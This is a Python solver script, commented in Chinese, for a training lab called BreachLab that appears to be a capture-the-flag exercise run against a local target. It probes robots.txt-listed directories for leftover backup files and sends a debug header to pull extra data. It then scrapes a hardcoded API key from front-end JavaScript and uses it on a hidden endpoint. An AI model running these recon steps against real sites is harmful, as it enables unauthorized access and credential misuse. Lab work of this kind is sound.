#!/usr/bin/env python3
"""01 · 信息收集自动化：robots.txt、遗留备份、调试响应头与前端硬编码密钥。

对应关卡：recon-backup / http-debug / js-secret
用法：python scripts/python/01_recon.py [--base-url http://127.0.0.1:8401]
"""
from __future__ import annotations

import re

from common import USER_AGENT, build_parser, new_session, normalize_base, require_flag


def main() -> None:
    args = build_parser("BreachLab · 信息收集自动化").parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)
    print(f"[*] 目标：{base}")

    # 1) robots.txt 暴露的目录 → 猜测遗留备份文件名
    robots = session.get(f"{base}/robots.txt", timeout=args.timeout)
    disallow = re.findall(r"(?im)^\s*Disallow:\s*(\S+)", robots.text)
    print(f"[*] robots.txt Disallow 条目：{disallow}")
    for path in disallow:
        directory = "/" + path.strip("/") + "/"
        for filename in ("config.json", "backup.zip", "config.js.bak"):
            url = f"{base}{directory}{filename}"
            response = session.get(url, timeout=args.timeout)
            if response.ok and "FLAG{" in response.text:
                print(f"[+] 发现遗留备份：{url}")
                require_flag("recon-backup", response.text)
                break

    # 2) 调试请求头：同一接口带 X-Debug 返回额外信息
    debug = session.get(f"{base}/api/status", headers={"X-Debug": "true"}, timeout=args.timeout)
    if debug.ok:
        require_flag("http-debug", str(debug.json().get("debug", {}).get("flag", "")))

    # 3) 前端 JavaScript 中的硬编码 API Key 与隐藏接口
    script = session.get(f"{base}/assets/target.js", timeout=args.timeout)
    key_match = re.search(r"apiKey:\s*['\"]([^'\"]+)['\"]", script.text)
    path_match = re.search(r"configPreview:\s*['\"]([^'\"]+)['\"]", script.text)
    if key_match and path_match:
        api_key, preview_path = key_match.group(1), path_match.group(1)
        print(f"[+] target.js 泄露 API Key：{api_key[:10]}…，隐藏接口：{preview_path}")
        preview = session.get(
            f"{base}{preview_path}",
            headers={"X-Api-Key": api_key, "User-Agent": USER_AGENT},
            timeout=args.timeout,
        )
        require_flag("js-secret", preview.text)
    else:
        print("[-] 未在 target.js 中找到 apiKey/configPreview")


if __name__ == "__main__":
    main()
